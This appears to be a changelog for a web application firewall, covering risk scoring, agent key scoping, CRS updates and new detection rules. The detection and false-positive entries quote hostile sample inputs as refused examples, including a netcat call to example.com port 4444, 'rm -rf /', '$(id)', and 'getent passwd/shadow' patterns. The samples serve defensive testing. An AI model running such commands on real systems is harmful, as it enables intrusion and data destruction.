- **Promotion is explicit and audited** (`policy.canary_promoted`), or automatic at window end when submitted with `auto_promote` (`policy.canary_auto_promoted`); an early automatic promotion is refused. `GET /api/policies/{id}/canary` returns the grouped state; `cancel` drops the edit as a recorded dead end. Snapshot-cache format 8 carries open canaries (deception settings and application field declarations carry 6 and 7 on main).
- **Boundary.** The shadow compares the managed-signature decision (scoped exclusions, thresholds, waivers); flood, bot and network decisions are single-evaluated because they consume shared state. Each canaried request runs at most one additional bounded managed inspection on the buffered prefix, and degrades to no sample when inspection slots are busy. `GET /api/policies/{id}/canary` names whether the comparison is active, so a window whose active or pending revision inspects no managed signatures reads as inactive rather than as a clean zero, and a sample batch the recorder could not store is logged. The automatic rollback trigger on baseline-route error rates is stage 2 (#356).

#### Application-scoped agent keys with tighten-only capability and hard caps (#224)


- **Agent keys can be bounded to a set of applications (schema 37).** A new `application_scope` on each MCP key lists the applications (sites) it may touch. Boundaries load with the key on every request, so recording or changing a scope takes effect on the key's next call, exactly like revocation. Keys recorded before this change keep their workspace-wide authority until an operator records an explicit array; a stored scope that fails to parse yields an empty set and denies everything except catalog-gated reads, so tampering fails closed. The scope is enforced on the key's own invocation path in `wrap`, reusing the per-application route classification from administrator scoping (#142): object reads follow the route's `site_id` filter, body writes follow their payload's application, and unresolvable workspace-wide routes are refused before any handler runs.
- **Reads and evidence stay inside the scope.** `list_applications`, `list_policies` and `list_rules` return only the key's applications; `get_dashboard`, `list_access_logs` and `get_request_details` carry the per-application filter (a single-application key gets its dashboard directly; a multi-application key is pointed at `list_access_logs` and the filtered dashboard/traffic routes); `get_request_details` refuses another application's request. `management_operation` follows the same boundary for every catalog route. `list_management_operations` reports the key its own boundary, and the key list shows each key's boundary plus its five most recent refusals.
- **Tighten-only keys (#224).** A key marked `tighten_only` may not loosen protection: it can only change rules it created itself (ownership from the audit trail), blocking rules must be activated for 60–3600 seconds and edited within the same bound, rolling a block back to a weaker action or turning a block into a weaker action is refused, policy saves are diffed against the prior spec inside the save's own transaction (paranoia levels may only rise, anomaly-score thresholds and body limits may only tighten, the signature set may not switch, other settings must not change), and applications may not be removed from a policy. The route allowlist for tighten-only keys covers rule proposals/edits/activations, rule replay, and policy saves; every other write is refused before handlers run.
- **Hard caps (#224).** `max_active_blocks` bounds a key's simultaneously-active blocking rules inside the activation's own transaction; `max_exclusion_seconds` bounds the expiry of scoped exclusions the key adds to a policy. Added scoped exclusions must carry an expiry, and the cap bounds how far out.
- **Scoped exclusions expire engine-side (schema 37 data).** `signature_exceptions` carries `expires_at`; an expired exception is skipped when the engine compiles, so a forgotten exclusion stops disarming its rules. New validations: expiry must be in the future and at most 30 days out.
- Every boundary refusal — scope, tighten-only, and cap — is audited (`agent.scope_refused`, `agent.tighten_refused`) and surfaces in the key's recent-refusals list, so an operator reviewing a key sees what it attempted and was denied.

#### Risk-scoring stage 5: measured efficacy (#212)


- **Client-risk efficacy scenarios.** `tests/efficacy_risk.py` scripts the two part-10 scenarios from the client-risk-scoring design against the isolated stack, with a feature-off control: the multi-request scanner (tier assignment reaches the challenge tier within a bounded probe count, the block tier under sustained probing, and the record decays below the log tier within two half-lives of stopping) and the shared-IP benign population (the legit corpus plus the held-out benign sets from one source IP with fingerprinting off, and over HTTPS with per-client TLS fingerprints and the bad actor interleaved — per-case zero false-positive rise, tier reach per identity, and the NAT separation). Tier actions are stage 3; the scenarios measure tier assignment, and the numbers are posted to the Scorecard (#108). The corpus/held-out/replay request plumbing moved to `tests/efficacy_lib.py`, shared with the single-request harness (no behavior change).

#### client risk scoring stage 4: operator tools (#211)


Risk-scoring surfaces for operators, on top of the stage 2 scoring core (#209):

- **MCP client-risk operations.** `GET /api/client-risk` and `GET /api/client-risk/{id}` join the `evidence` scope and `POST /api/client-risk/{id}/forgive` the `enforce` scope of the MCP operation catalogue, so agents can list scored clients, explain one record's contributions, and forgive it.
- **Forgive.** Forgiving a client risk record zeroes it in one operation: the decayed view is returned (prior score and tier) and the record is deleted, clearing any block stored on it (enforcement arrives with stage 3, #210). Forgiving is not exemption — the client starts from zero and re-accumulates. Ids are opaque base64; foreign, expired or already-forgiven ids return the same 404 with no existence oracle and nothing audited. Successful forgiveness is audited as `risk.client_forgiven` with the actor, the record id, and the prior score and tier.
- **Policy editor.** The client risk policy section (mode with `off`/`observe`, weights, thresholds, half-life, block minutes, escalation factor) is editable in the dashboard; absence from the spec means off, and block mode arrives with stage 3.
- **Investigation risk column and tier filter.** Access-log rows carry a Risk column (tier headline, degradation notes, em dash for clean rows) and a `min_risk_tier` filter (`log`/`challenge`/`block`/`long_block` — rows whose client risk reached at least that tier) on the dashboard, the API and the bounded export.

#### Client risk enforcement tiers act on the tier ladder (#210)


- **Enforce mode ships the stage 3 tier ladder.** A policy's `client_risk.mode` gains `enforce` alongside `off` and `observe`. The request's contributions are added before the thresholds are compared, so the boundary-crossing request is acted on, not the next one. The challenge tier routes the request through the existing bot-challenge flow — the same caps, the same clearance grant, one challenge per request regardless of the mechanism — and degrades to the log tier's signal-only behavior when challenges are off or the endpoint is a machine endpoint; it never blocks. The block tier answers `429` with a `Retry-After` of the remaining seconds (`block_minutes`, default 10, doubling per subsequent block inside the decay window; the ladder restarts at the base duration after the score has stayed under the block threshold for one half-life), a standing block holds for its duration, and the long-block tier is a flat 24 hours. Permanent blocks are never automatic.
- **The decision is ordered and scoped.** It runs after network access and the per-request rules — a clear attack still blocks per-request, and network access still wins — and only for a request that would otherwise reach the upstream. The evaluated record is the fingerprint's when the request carried one (a shared egress cannot raise other fingerprints' tiers behind a NAT) and the resolved IP's otherwise. Enforce mode fails closed with `503` when the risk state cannot be evaluated, mirroring the bot layer's state-unavailable precedent; in Observe mode a shared-backend error still only signals. The response-time contributions — the upstream 4xx and the failed-challenge attribution (weight 8, once per challenge id, the same evidence observe mode reads) — still land after the response completes and affect the next request's evaluation, so a bot that ignores challenges escalates to the block tier at the same rate in both modes. A request the per-request rules blocked never reaches the tier evaluation, so its managed-rule hits do not accumulate in enforce mode (the design doc scopes this observe/enforce asymmetry).
- **Visibility.** Tier actions record `risk_challenge`, `risk_block` and `risk_long_block` alongside `risk_elevated`; the evidence object's `blocked_until` now carries the enforcement block's end. Both state backends (memory and Redis/Dragonfly, whose Lua script runs the same ladder server-side) persist `block_until`, the escalation count and the reset clock. A new Scenario 1 phase in the efficacy harness drives a multi-request scanner: a control run with the feature off forwards every probe, enforce mode reaches the challenge tier in bounded requests and the temporary-block tier under sustained probing, and the record's half-life arithmetic is asserted against the decay claim.

#### client risk scoring, stage 2: Observe mode (#209)


- **A per-client risk score now accumulates across requests.** Single-request controls miss the patient scanner: ten probes in an hour, each below every threshold, each allowed. A policy can now set `client_risk` (`mode: observe` only in this stage; absence means off) and every request contributes weighted signals to a decayed score for that client — managed-rule hits (default 2 points), scanner-path requests (1), upstream 4xx responses (1), challenge failures (8), flood denials (1) — with an exponential half-life (default 1800 s) and thresholds at 10/25/50/100 points for the log/challenge/block/long-block tiers. Stage 2 takes no traffic action: crossing the log tier adds the `risk_elevated` signal to the access row and nothing else.
- **Scores ride the shared rate-state backend and TTL out.** Records key on a purpose-separated, site-scoped install-key HMAC of the resolved client IP (or the stored fingerprint HMAC where fingerprinting is enabled) — the fingerprintMAC construction — so keys cannot be correlated across applications or reversed without the key. Memory mode applies the same lazy decay; shared mode runs the read-modify-write as one fused Lua round trip inside the rate-state timeout envelope. Records expire after ten half-lives (default 5 hours, bounded 1–72 h); there is no PostgreSQL table of scores.
- **`GET /api/client-risk?site_id=N` lists a site's highest-scoring clients; `GET /api/client-risk/{id}` explains one record** — per-signal contribution counts and points, decayed score, tier, first/last seen, expiry. Foreign or expired ids return 404. Administrator-session routes; documented in the [management API](docs/management-api/11-shared-counters.md#client-risk-scoring).
- **Cost.** Measured on the per-request benchmark: 140 ns and 96 B per contribution in memory mode ([benchmarks](docs/benchmarks.md#client-risk-scoring-cost-2026-12-21)); the shared mode rides the existing rate-state round trip. The upstream-4xx contribution is applied after the response completes and is dropped, signalled, never blocking, under backend pressure.
- **Upgrade note.** Off by default: existing policies have no `client_risk` object and see no change. The bot-challenge solver now attributes a challenge-failure contribution when a signed challenge is solved after expiry or its answer attempts are exhausted, and caps verification capacity at 100,000 clearances (503 when exceeded); a block-mode write is rejected until stage 3.

#### published engineering standard, enforced lint and vulnerability checks in PR CI (#203)


- **Engineering standard.** `docs/engineering-standards.md` states the rules every change meets — errors checked or propagated with context, bounded execution, validated trust boundaries, unit size limits, single-owner resources, no secrets in logs, tested behavior, documented exports, no dead code, evidence before "done" — each with a compliant Go example, linked from the contribution guide and docs index.
- **Strict lint profile, ratcheted.** `.golangci.yml` (golangci-lint v2) carries the strict profile: the standard set plus bodyclose, contextcheck, cyclop, errchkjson, errorlint, exhaustive, forcetypeassert, funlen, gosec, misspell, nilerr, noctx, revive, rowserrcheck and related analyzers, with functions ≤ 60 lines, cyclomatic complexity ≤ 10 and nesting ≤ 4. PR CI lints only new and changed lines (`--new-from-rev` at the PR base), so the known legacy backlog (#202) does not block unrelated work while it is burned down package by package.
- **govulncheck in CI.** Every pull request and a weekly run on `main` fail on any reachable vulnerability.
- **`make lint`** runs the same pinned checks locally.

#### Operator-declared rich-text fields (#192)


- **Benign editor saves no longer block on their own markup.** Rich-text editors submit markdown and HTML that CRS scores as attacks: a landing-page save with `<section style=…><h2>…</h2>` fires libinjection's XSS detector (941100) and the HTML-tag rule (941160), a markdown article with a ```bash fence fires the command rules (932235, 932370) — at the default threshold of 5, either save blocks. The new `managed_signatures.rich_text_fields` option (a list of at most 32 declarations, each a `path_prefix` and up to 16 `argument_names`) names the arguments that carry such content, scoped the way scoped exclusions are. On those fields only, the weight of 941100, 941160, 932235 and 932370 is not counted toward the inbound threshold; the waived hits stay in the rule IDs, are listed in `rich_text_waived_rule_ids` and add the `rich_text_waived` signal, so a review can see exactly what was waived. Every other rule still counts on the declared fields — a script tag (941110), an event handler (941120), a `javascript:` URI (941170/941210) or `941390` payload in a declared field keeps the request blocked — and all rules count everywhere else, including the same argument names on other paths and other arguments of the same request. Declarations are validated with named 400s (unknown keys, missing or non-`/` path prefixes, name shape, count caps), canonicalized so identical declarations share one engine, composed by union when policies stack, and editable as a JSON textarea in the policy editor.
- **Upgrade note.** Off by default: no declaration, no change — existing policies keep their exact behavior. The waiver set is fixed to the four rules above; it deliberately excludes the script-tag, event-handler and URL-scheme XSS classes. The form-003/form-005 corpus saves (markdown draft, landing-page HTML) pass with declarations for their fields while attack payloads in those same fields still block.
- **Docs twins repaired.** `docs/management-api.md` and `internal/app/agent_management_contract.md` are byte-identical again (CI `cmp`): the contract had missed the #165 XML-prose tail and the #171 `xml_inspection_strict`/`xml_media_types` sentences, and the API doc carried a doubled `header_inspection` word; both files now carry the identical paragraph including this feature.

#### Inspect custom request header values (#169)


- **Injection in application-defined headers is detected.** At paranoia level 1, CRS runs its SQLi, command-injection, XSS, LFI, PHP and Java detectors on arguments and cookies but only on a few named headers, so a payload in a header such as `X-Customer-Id` or `X-Forwarded-For` was not inspected. Managed signatures now add the values of such headers to the main signature pass as arguments named `header.<lower-case name>`: the same detectors, threshold, prose confirmation and exclusions apply, and a scoped exclusion can name the header as parameter `header.<name>`. Skipped: credentials (`Authorization`, `Proxy-Authorization`, `Cookie`), headers CRS inspects itself (`User-Agent`, `Referer`), registered fields with their own grammar (`Accept*`, `Cache-Control`, `Content-*`, `If-*`, `Range`, `Origin`, `Forwarded`, `Via`, CORS request headers, W3C trace context, every `Sec-*` field, …), and syntax-free values (letters, digits and `_.:-` only, optionally in a comma list: ids, IP addresses, versions, tokens), which cannot carry an injection. Bounds: 64 inspected values and 16 KiB per value; exceeding one records inspection `header_limit` and rejects in Block. Matches add the `header_signature` signal and a `header_fields` list naming the headers, never their values. Inspected header values count toward `argument_limit`.
- **Cost.** Each inspected value costs about as much as one query parameter (roughly 0.2–0.3 ms on the reference benchmark). Syntax-free and skipped headers cost nothing, so a typical proxied request inspects zero or one value.
- **Upgrade note.** This is on by default for every policy with managed signatures, including existing ones. A request whose custom header carries what CRS blocks in a parameter is now blocked too. To scope it, add a scoped exclusion with parameter `header.<name>`; to restore the previous behavior for a policy, set `managed_signatures.header_inspection` to `off`.

#### Structural confirmation of GraphQL documents (#166)


- **Valid GraphQL documents no longer block on query syntax alone.** CRS reads GraphQL selection syntax as SQL or shell: `user(id: …)` matches the SQL function-call rule 942190, the Relay field `node` the command-name rule 932235, and so on. Managed signatures now parse the GraphQL-over-HTTP argument (`query` in the query string or form, `query` in a JSON body or in each element of a batch) with a strict, bounded GraphQL executable-document parser. When every value of that argument is a valid document, the weight of command-injection (932), XSS (941) and SQLi (942) regex rules on it is not counted toward the inbound threshold, and the document's string literals, decoded, are run through the CRS attack detectors on their own; a literal those detectors block still blocks. libinjection rules (941100, 941101, 942100) on the whole argument, every other rule family, and every other argument (variables, operation name) always count. A value that does not parse, or exceeds a bound (64 KiB per document, 20,000 tokens, depth 64, 256 string literals), scores exactly as before. A request that would confirm more than sixteen documents — a large batch — confirms none of them, so every document in the batch scores exactly as before; the cap is a count and never depends on the order the arguments happen to be iterated in (#176). The result names the arguments in `graphql_fields` and the rules in `graphql_waived_rule_ids`, and the access log carries the `graphql_confirmed` signal. Literals inspected and matched appear in the `decoded` evidence with the chain `graphql_string`.
- **Upgrade note.** This is on by default for every policy with managed signatures, including existing ones, and works independently of `prose_confirmation` and `decode_inspection`. The opt-in "Add GraphQL exception" preset keeps working. To restore the previous behavior for a policy, set `managed_signatures.graphql_confirmation` to `off`.

#### UNC and administrative-share paths are detected (#162)


- **Two detection-pack rules.** A UNC path to an administrative share (`\\host\c$\…`, `admin$`, `ipc$`, forward-slash forms, any host including IPv6) and the NT device-namespace prefixes (`\\?\`, `\\.\`, `\\??\` followed by a drive, a separator or a device word) now add critical weight to the inbound score (pack rule IDs 600060 and 600061, class `path-traversal`). Plain traversal rules look for `../` and sensitive file names; these shapes match neither.
- **Precision.** Legitimate SMB shares (no `$`), custom hidden shares (`\\server\archive$`), plain Windows paths and prose that mentions a dollar amount or the UNC syntax do not match.
- **Coverage.** Query parameters, form fields, JSON values (escaped backslashes), single path segments (through path inspection), Base64-encoded values (through decode inspection) and percent-encoded values in placements no request parser decodes (multipart parts, JSON strings), through the pack rules' `urlDecodeUni` transform. Signed feed release 16.

#### The detection pack catches lookup and arithmetic commands outside the CRS PL1 lists (#161)


- **New pack rules 600080–600082 (class `shell-commands`).** Each needs a shell separator or substitution (`;` `|` `&`, newline, backtick, `$(`) right before the command. 600080 covers `getent` with an NSS database name (`hosts`, `passwd`, `shadow`, …). 600081 covers `dig`, `host`, `drill`, `nslookup` or `resolvectl query` with a dotted host name, after options. 600082 covers Windows `set /a` with an arithmetic expression. Prose such as "; host the dinner" or "plan && set a goal" does not match.
- **Upgrade note.** Policies with `managed_signatures.detection_pack` on, the baseline default, get these rules with the next community feed release. A field where users paste shell sessions (for example a support form) can now score. Exclude the rule IDs, scoped to that field, or turn `detection_pack` off to restore the previous behaviour.

#### Aegis detection pack (#149)


- **SecLang detection files ship in the community feed (schema 4).** The signed community release now carries a second artifact kind: a detection pack of ModSecurity-syntax files under `rules/community/detections/*.conf` (NoSQL query operators, LDAP filter injection, SMTP/IMAP command and header injection, server-side template and SSI injection, modern XSS variants). Schema-4 manifests must declare the pack; schema-3 manifests must not carry one, so older engines reject the new artifact kind cleanly at the strict manifest gate instead of mis-parsing it. The pack travels with the same cosign signature, ZIP digest, revision guard and growth caps (≤32 files, 64 KiB per file) as the rule set.
- **Pack rules score through the CRS anomaly engine.** A policy enables `managed_signatures.detection_pack` (baseline default; the web editor exposes it as a checkbox); the engine mounts the pack next to CRS and compiles it into the same WAF. Pack rules use Aegis IDs 600000–609999, run in phase 2 exactly — after CRS initialization, before the blocking evaluation — and carry no disruptive actions: they add to `tx.inbound_anomaly_score_pl1`, so the operator's mode, paranoia level and thresholds keep deciding. Excluded rule IDs and scoped exclusions accept pack IDs like CRS IDs; request attribution names the feed-shipped pack rules.
- **Upgrade note.** Existing baseline policies gain `detection_pack: true` exactly once on upgrade (schema 36 stores per-feed packs); an operator who turns it off afterwards keeps that choice. The one-time marker is the field's presence in the spec, mirroring the community-mitigations upgrade.
- **Code-execution families join the pack (#222).** `rules/community/detections/code-exec.conf` (IDs 600050–600054, release 12) scores three families CRS 4.30 at PL1 does not: YAML language-specific object-constructor tags (`!!python/`, `!ruby/object:`, `!!javax.`; core-schema `!!int`/`!!str`/`!!binary` casts do not match), VBScript evaluation and COM construction calls with an operand (`eval request("…")`, `ExecuteGlobal(chr(…)`, `Server.CreateObject("…"`; prose naming Execute/CreateObject carries no argument list and does not match), and version-control argument injection (`--exec=`, `--upload-pack=`, `--receive-pack=`, `-oProxyCommand=` values starting a command substitution, and the git `ext::` transport invoking a shell). All five rules are scoring-only with word-boundary anchors; the recorded held-out set (#222, 14 attacks including 3 controls, 11 benign look-alikes) passes 14/14 with every benign held, red-first against the pre-rule state (3/14).

#### Prose confirmation for SQLi/XSS regex hits (#148)


- **Plain sentences no longer block on SQL/JavaScript keywords alone.** CRS's SQLi (942) and XSS (941) regex rules score words such as "union … select" or "JavaScript:" even in ordinary text, and one critical hit blocks at the default threshold. Managed signatures now apply the inbound threshold themselves (CRS rule 949110 runs as `pass`): a regex-only SQLi/XSS hit does not count toward the threshold for a request argument whose raw value is plain prose (words and numbers separated by spaces and `,.!?:`, at most 4 KiB, no quote, operator, bracket or markup) and in which libinjection finds neither SQLi nor XSS. The hit is still logged, the result names it in `prose_waived_rule_ids` and the access log carries the `prose_unconfirmed` signal. libinjection rules (941100, 941101, 942100), every other rule family, and values in headers, cookies or paths always count. The Base64 decode pass (`decode_inspection`) is unchanged: decoded values are scored by CRS's own threshold rule.
- **Upgrade note.** This is on by default for every policy with managed signatures, including existing ones. To restore the previous behavior for a policy, set `managed_signatures.prose_confirmation` to `off`.

#### Decode-and-inspect for Base64 payloads (#147)


- **Base64-encoded values are inspected.** Managed signatures now decode argument, cookie, header, path-segment and raw-body values that are Base64 (either alphabet, padded or not, up to 2 nested layers) into text (valid UTF-8, control characters kept) and run them through the CRS attack detectors (LFI, RFI, RCE, PHP, generic, XSS, SQLi, Java) with the policy's paranoia, threshold and exclusions. Credential headers (`Authorization`, `Proxy-Authorization`) and encoded binary are skipped. Blocks carry the `decoded_signature` signal and a `decoded` evidence list naming the field, the transformation chain and the rule IDs, never the decoded text. Bounds: 512 values, 256 KiB decoded text per request, 64 KiB per encoded text value, 2 layers; exceeding one records inspection `decode_limit` and rejects in Block mode.
- **Upgrade note.** This is on by default for every policy with managed signatures, including existing ones. A request whose Base64 text decodes to something the CRS detectors already block in plain form is now blocked too. To scope it, add a parameter-scoped exclusion (it covers the decoded form of that parameter); to restore the previous behavior for a policy, set `managed_signatures.decode_inspection` to `off`.

#### Per-application administrator authority scoping (#142)


- **Administrators can be limited to explicit application sets.** An administrator record now carries an application scope: `all` — the default, and the scope every existing administrator keeps — or an explicit array of application ids, set at creation (`POST /administrators` with `application_scope`) or later (`PUT /administrators/{id}/scope`, owner-only; an administrator cannot change their own scope). The scope is loaded with the session and enforced by the gateway on every request before any handler runs, fail closed: a scoped administrator may operate only on their applications (sites, per-site settings, application access, custom rules, policies, rule feeds, log reads filtered by an in-scope `site_id`), while workspace-wide authorities, unfiltered collection reads and unresolvable objects are denied with 403. Self-service (password, MFA, sessions) is unaffected, and changes bind existing sessions immediately. `administrator.created` and `administrator.scope_changed` audit rows record the role and scope context.
- **Upgrade note (schema 35).** Existing installations add the `application_scope` column with the default `"all"`; every pre-existing administrator keeps full authority until an owner narrows them explicitly.

#### MCP contract documents the policy write/rollback payloads and every catalog route (#113)


- `get_management_contract` accepts an optional `operation` pattern (for example `POST /api/policies/{id}/rollback`) and returns only that operation's documentation and required scope instead of the whole contract.
- The contract documents the policy create/replace, history, rollback and delete payloads from the handlers: the `policyInput` wrapper (`spec`, `applications`, `revision`, `refresh_rules`, `refresh_rule_ids`), revision and 404/409 semantics, the `{revision,target_revision}` rollback body and `{"rolled_back":true}` response.
- The contract ends with a complete MCP operation index (all 124 catalog routes with their required key scopes). Tests enforce that every catalog route stays documented and that index scopes match the live scope function.

#### administrators can sign in through one OIDC provider (#100)


- **Single OIDC provider for administrator sign-in (schema 39).** Configured owner-side with `PUT /api/administrators/sso`: issuer (HTTPS), client id, a client secret sealed at rest, an optional CA and the role claim name (default `aegis_role`). The browser sign-in is one flow row per attempt — browser-bound, PKCE and nonce, ten minutes, single use — and the callback verifies the ID token's issuer, audience, nonce and signature before anything else. Multi-factor enforcement belongs to the provider; the management plane requests only `openid`.
- **Accounts provision on first sign-in with no local password.** The name comes from `preferred_username`, then email, then the subject; a collision with an unrelated local account is suffixed, never linked. Local sign-in treats these names exactly like unknown usernames, and the self-service password and MFA-disable routes refuse them, so a provider account cannot be taken over locally.
- **The provider is authoritative for roles, within the workspace's invariants.** The role claim — a string or a one-element list — must be exactly owner, operator or read_only; anything else is refused with 403 and audited, never defaulted. The role follows the claim at every sign-in, but a sign-in that would demote the last owner is refused with 409. Roles, application scope and every route-role check apply to SSO sessions exactly as to local ones.
- **Local sign-in always remains the recovery path.** SSO configuration cannot disable local password sign-in, and the host-side reset token works for any account, SSO-provisioned included. Application sign-in sessions remain a separate plane: an application session cookie can never satisfy administrator authentication (tested).
- The dashboard login page offers single sign-on when the provider is enabled, and the endpoints stay out of the MCP operation catalog (account authority, like the rest of `/api/administrators`).

#### OIDC and LDAP application access


- Add an Application access workspace with provider presets, encrypted credentials, connection diagnostics, per-application groups/roles and session revocation. Support OIDC authorization code flow with PKCE, LDAPS and mandatory LDAP StartTLS.
- Expose the complete configuration and operational workflow through the API and MCP. Application assignment changes use exact-candidate simulation with synthetic identities; provider edits and session revocation have explicit Enforce permissions.
- Keep authentication independent of WAF modes and network bypass. Bind sessions to application/provider revisions, validate them across replicas, exclude login credentials from traffic capture and deny protected traffic during database failure.
- Restrict callbacks to the assigned enabled provider and exact HTTPS URL; reject ambiguous parameters and validate returned issuer identity, including advertised issuer requirements pinned to the login flow.
- Schema 27 and sealed snapshot format 3 require a successful database refresh after upgrade. Existing applications remain public until access is enabled. [Setup, API contract and upgrade behavior](docs/application-access.md).

### Changed

#### Bundled OWASP CRS updated to v4.32.0 with stored-set compatibility (#714)


- **New installations receive OWASP CRS v4.32.0.** The bundled CRS module moves from v4.30.0 to v4.32.0 (`crs/v4` and its test module). Policies pinned to a stored v4.30.0 set keep their exact bytes and behavior; the method allowlist logic in `internal/app` accepts both the v4.30.0 plain list and the v4.32.0 pipe-wrapped list, with engine tests for each shape.
- **Rule references audited against v4.32.0.** All rule numbers used by exceptions, confirmations, detection pack notes, presets and documentation exist in v4.32.0. Rules whose patterns or targets changed were reviewed and updated where needed: the 942550 placeholder pattern follows the new regex for v4.32.0 sets while stored v4.30.0 sets keep the v4.30.0 expression, 932120 command names are read from its inline regex now that the data file is gone, and new SQL boolean pair helpers 942130/942131 are removed alongside scoring rules 942133/942134 for parameter-scoped exclusions. Rules split or moved by upstream (932200/932400, 932271) are unreferenced by Aegis and require no exception change. A new test fails when a rule number named in product code is absent from the bundled set.
- **PowerShell command names behind encoded bytes stay blocked.** The v4.32.0 inline rule accepts a command name only at the start of a value or behind a non-word character; a percent-encoded byte (such as `%0a` or `%20`) ends in a word character, and a backslash-hex escape (`\x0a`) loses its backslash to the rule's `t:cmdLine` transform and leaves `x0a`, which ends in a word character too, so either shape in front of a PowerShell command no longer matched. The compiled engine widens only that boundary to accept a percent-encoded byte and the post-`t:cmdLine` residue of a backslash-hex escape; the stored set bytes, checksum, rule id and confirmation behavior stay unchanged.
- **Upgrade note.** Existing policies keep their loaded v4.30.0 set and behave as before. Load or select the v4.32.0 bundled set explicitly to use the new rules.

#### One Live traffic page with status, map, applications, trend and log (#590)

- **Status first.** The Live page now opens with the server's plain-language status, its advice and one filter button per incident, followed by four live figures. Every figure, status, label and advice comes from the shared live traffic summary; the page counts nothing itself.
- **One filter for everything.** The search field and the removable filter chips narrow the world map, applications, trend chart, ranked lists and request log together. Escape clears filters and `/` moves to the search field.
- **Map, applications, trend and lists.** The world map uses the Natural Earth projection of the bundled shapes without Antarctica, shades countries, marks the attack source, shows your network as its own circle and draws moving requests from a capped sample. Applications show status, 30-minute trend, let-in and blocked counts, idle applications folded away and a separate row for requests that matched no application. The half-minute trend chart and the who-and-what lists complete the page.
- **Simple, Analyst, Pause and Wall view.** Simple gives the log in plain sentences; Analyst adds results, clients, locations, path class, rules, the full table, summary copying and CSV copying that neutralises spreadsheet formulas. On a phone the Analyst table restacks each row into labelled fields instead of clipping its columns. Pause freezes the page and counts waiting requests. Wall view fills the screen and Escape leaves it.
- **Log details.** The bounded event tail now carries the recorded path class, the server's block kind and name, matched rule ids, result and observed state. The log shows that path class and never a query string, keeps an open row open, links to retained request details, and holds still while someone is reading.
- **Ranked lists.** The where-from, what-was-tried, stopped-addresses and rules lists open past their first six rows on request, so every entry the summary sends is reachable from the keyboard. Where-from rows rank by the request count they show, with unknown places and your network after them; the map panel keeps the map's own height beside a longer applications list.
- **Selected application and unmatched traffic.** `site_id=0` on the live summary and the event tail selects requests that matched no application, so the "No matching application" row filters like any other. A caller limited to some applications is refused `site_id=0`.
- **Removed parts.** The separate world-map view and the Live traffic flow panel, their scripts, styles and fixture are removed; the Live page replaces them.

#### Live traffic aggregates follow the caller's application scope (#588)

- **Scoped live-traffic reads.** The per-application fields of `GET /api/live-traffic` — `application_totals` and `application_status` — now follow the caller's application scope, like every other read: a dashboard account or API/MCP agent key whose authority covers only some applications receives entries for those applications only, selected application or not. Unscoped callers keep the workspace-wide aggregates the Live traffic flow panel is built on, and the events feed, the one-application detail read and the dashboard are unchanged.

#### Restaurant menu allergen legends are no longer refused as shell commands (#568)


- **Menu allergen legends pass by default.** A restaurant menu that saves an allergen legend such as `A = gluten, C = egg, D = fish, G = milk` was refused as a Unix shell command by rule 932235, which read the word behind the equals sign (`fish`) as a command. Prose confirmation now leaves its weight out when every value of the matched argument is a plain menu document: blank lines, a weekday footnote such as `* Fridays only`, capitalised dish lines that carry an allergen code, and legend lines of upper-case letter keys and plain words, at most 16 KiB. A bare `=` is not a shell command separator, so the word behind it is never in command position; the one form that runs the word, an assignment attached to its name with a blank after the equals sign such as `name= fish`, is refused.
- **What still blocks.** Any shell separator, redirection, quote, substitution, comment, path, lower-case line start, a dish line with a price but no allergen code, a second value of the field that is not such a menu, or a match elsewhere in the request keeps the weight: `x= fish arg`, `D = fish, G = milk | nc example.com 4444`, `...; curl`, `... && wget`, a newline followed by `nc example.com 4444` or `rm -rf /`, `$(id)` and backticks stay refused. A wiki section heading such as `== History ==`, a theme CSS save with `@import`, an SVG diagram and a directory distinguished name keep their weight (known limits).
- **Evidence.** The hit stays in the rule IDs and is listed in `prose_waived_rule_ids` with the `prose_unconfirmed` signal, under the existing `managed_signatures.prose_confirmation` setting (`on` by default; `off` in any stacked policy applies).
- **Upgrade note.** On by default for every policy with managed signatures, including existing ones. Set `managed_signatures.prose_confirmation` to `off` to restore the previous behavior.

#### New installations keep traffic logs for 24 hours by default (#559)

- **New installations keep traffic logs for 24 hours by default.** Traffic logs and captured samples now default to 24 hours on a fresh installation (1–8,760 hours configurable, shared by all applications and replicas); administrative audits keep the separate 720-hour default. Existing installations keep their stored value, including the former six-hour default. Schema 48 changes only the `log_settings.retention_hours` column default and never rewrites the stored row; an upgrade test starts from a stored six-hour value and confirms it is unchanged.
- **Upgrade note.** Change the window under **System → Logs & retention** or with `PUT /api/log-settings`; the audit window must stay at least as long. Measured PostgreSQL 18.6 storage is about 84 MiB per 100,000 stored requests including all `access_logs` indexes (90% allowed and 10% blocked synthetic rows). At 10 requests per second, a six-hour window holds about 216,000 requests (about 180 MiB) and the 24-hour default holds about 864,000 requests (about 720 MiB); optional captured samples add to this.

#### Function-call expressions naming credentials or system tables are refused again (#542)


- **Credential and system names keep their weight.** The function-call exception for automation expressions (#484) accepted any plain field name as an argument, so `trim(password)`, `lower(user_password)`, `trim(token)` or `trim(information_schema)` were treated like `trim(message)`. The weight of 942100 and 942151 is no longer left out when an argument is a name that stands for a credential (`password`, `passwd`, `pwd`, `passphrase`, `secret`, `token`, `apikey`, `hash`, `salt`, `credential` and similar) or names a system table or column (`table_name`, `column_name`, `information_schema` and similar). Names are compared as whole words without regard to case, split at underscores and capitals, so `user_password` and `userPassword` are found and `tokenizer` is not.
- **Ordinary expressions still pass.** `trim(message)`, `lower(email)`, `concat(name, ' <', email, '>')` and `length(message) > 20` keep the exception. The hits stay in the rule IDs and are listed in `prose_waived_rule_ids`.

#### Live traffic flow open row explains what was blocked and where it came from (#528)

- **Open-row blocked explanation.** Opening an application row in Live traffic flow now shows a fixed headline and sentence chosen from the most common block type, LAN majority, whether one address supplied at least half, and whether Aegis refused the requests or only recorded them under Observe. A Normal row says "Nothing unusual here"; a LAN majority says "A device on your own network is being blocked". Type bars show up to three block types plus Other and source bars show up to two addresses plus Other addresses, marking LAN addresses and showing currently matching address-object names. View blocked requests opens the newest five blocked requests with time, address, method, path class and type, plus a View all blocked requests link to Activity filtered to the application and blocked requests.
- **One-application detail endpoint.** `GET /api/live-traffic/applications/{id}` (optional `source=lan|internet`) returns the last-minute blocked breakdown for one application: blocked and stopped counts, LAN/internet split, capped type and source totals that sum to the blocked count, and the newest five. One server-side reason list maps recorded enforcement evidence — matched managed rule families, rate limit, login protection, bot checks, country, access rules, client risk, API contract and custom rules — to fixed types; unknown reasons are Other. The row reads it only while open and at most every three seconds; Pause updates freezes it. It shares the live feed's permissions, is exposed to read-scoped MCP keys and never returns query strings, bodies or cookies; recorded text is bounded and rendered as text.
